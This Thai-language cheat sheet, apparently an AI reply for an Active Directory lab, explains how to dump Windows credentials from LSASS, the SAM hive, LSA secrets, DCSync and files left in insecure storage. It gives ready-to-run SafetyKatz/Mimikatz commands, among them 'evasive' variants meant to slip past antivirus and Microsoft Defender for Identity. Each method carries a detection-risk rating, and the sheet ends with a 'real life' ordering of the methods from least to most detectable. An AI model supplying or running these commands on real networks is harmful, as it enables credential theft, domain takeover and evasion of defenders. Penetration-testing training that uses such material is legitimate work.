### 1️⃣ LSASS Process (Memory)

**เปรียบเหมือน:** พนักงานธนาคารที่จำ PIN ทุกคนไว้ในหัว

**ได้อะไร:** NT Hash, AES Keys, Kerberos Tickets ของ user ที่ login อยู่

**ต้องการสิทธิ์:** Admin / SYSTEM

```powershell
# SafetyKatz (ตัวที่ใช้ใน lab)
SafetyKatz.exe "sekurlsa::ekeys"

# หรือแบบ evasive (หนี AV ดีกว่า)
SafetyKatz.exe "sekurlsa::evasive-keys"
```

⚠️ ความเสี่ยงถูกจับ: **🔴 สูงมาก** — EDR จับตา LSASS ตลอดเวลา

---

### 2️⃣ SAM Hive (Registry)

**เปรียบเหมือน:** สมุดบัญชีท้องถิ่นของเครื่องนั้นๆ

**ได้อะไร:** NT Hash ของ **Local User** ทุกคนในเครื่อง (ไม่ใช่ domain user)

**ต้องการสิทธิ์:** SYSTEM

```powershell
# ต้อง elevate ก่อนแล้วค่อย dump SAM
SafetyKatz.exe "token::elevate" "lsadump::evasive-sam" "exit"
```

⚠️ ความเสี่ยงถูกจับ: **🟡 กลาง**

---

### 3️⃣ LSA Secrets / SECURITY Hive (Registry)

**เปรียบเหมือน:** ห้องนิรภัยลับที่เก็บ password ของ service ต่างๆ

**ได้อะไร:** Service Account passwords (มักเป็น plaintext!), Domain Cached Credentials

**ต้องการสิทธิ์:** SYSTEM

```powershell
# ดึง LSA Secrets — ได้ทั้ง hash และบางทีได้ plaintext
SafetyKatz.exe "lsadump::evasive-lsa /patch" "exit"
```

💡 **เคล็ดลับ:** Service Account มักมี password ไม่เปลี่ยนและสิทธิ์สูง ถ้าเจอ plaintext = jackpot!

⚠️ ความเสี่ยงถูกจับ: **🟡 กลาง**

---

### 4️⃣ DCSync (Network — ไม่ต้องแตะเครื่อง DC!)

**เปรียบเหมือน:** แกล้งทำเป็น DC แล้วขอ sync ข้อมูลจาก DC จริงๆ

**ได้อะไร:** NT Hash + AES Keys ของ **ทุก user ใน Domain** รวมถึง krbtgt!

**ต้องการสิทธิ์:** Domain Admin หรือมี Replication Rights บน Domain Object

```powershell
# DCSync ดึง hash ของ krbtgt
SafetyKatz.exe "lsadump::dcsync /user:dcorp\krbtgt" "exit"

# แบบ evasive (หนี MDI ดีกว่า)
SafetyKatz.exe "lsadump::evasive-dcsync /user:dcorp\administrator" "exit"

# ดึงจาก domain อื่น (parent domain)
SafetyKatz.exe "lsadump::dcsync /user:mcorp\krbtgt /domain:moneycorp.local" "exit"
```

⚠️ ความเสี่ยงถูกจับ: **🟡 กลาง** — MDI จับได้ แต่ไม่ต้องแตะ LSASS

---

### 5️⃣ Insecure Storage (ของวางลืม)

**เปรียบเหมือน:** กระเป๋าตังค์ที่วางลืมกลางถนน

**ได้อะไร:** Plaintext password ตรงๆ เลย!

**ต้องการสิทธิ์:** User ธรรมดา

```powershell
# ดู PowerShell history
type C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# หาไฟล์ที่น่าสนใจใน share
# (ใช้ PowerView)
Find-InterestingDomainShareFile
```

⚠️ ความเสี่ยงถูกจับ: **🟢 ต่ำมาก** — แค่ดูไฟล์ ไม่ต่างจาก user ปกติ

---

## 📊 ตารางสรุป ฉบับรวดเร็ว

| #   | แหล่ง            | คำสั่งหลัก                    | สิทธิ์ที่ต้องการ        | เสี่ยงถูกจับ |
| --- | ---------------- | ----------------------------- | ----------------------- | ------------ |
| 1   | LSASS            | `sekurlsa::ekeys`             | Admin                   | 🔴 สูงมาก    |
| 2   | SAM Hive         | `lsadump::evasive-sam`        | SYSTEM                  | 🟡 กลาง      |
| 3   | LSA Secrets      | `lsadump::evasive-lsa /patch` | SYSTEM                  | 🟡 กลาง      |
| 4   | DCSync           | `lsadump::dcsync /user:...`   | DA / Replication Rights | 🟡 กลาง      |
| 5   | Insecure Storage | `type`, `dir`, PowerView      | User ธรรมดา             | 🟢 ต่ำมาก    |

---

## 💡 กลยุทธ์ในชีวิตจริง

เริ่มจากของเสี่ยงน้อยไปมากเสมอ:

**Insecure Storage → LSA Secrets → SAM → DCSync → LSASS (สุดท้ายจริงๆ)**

อยากรู้เรื่องไหนต่อครับ?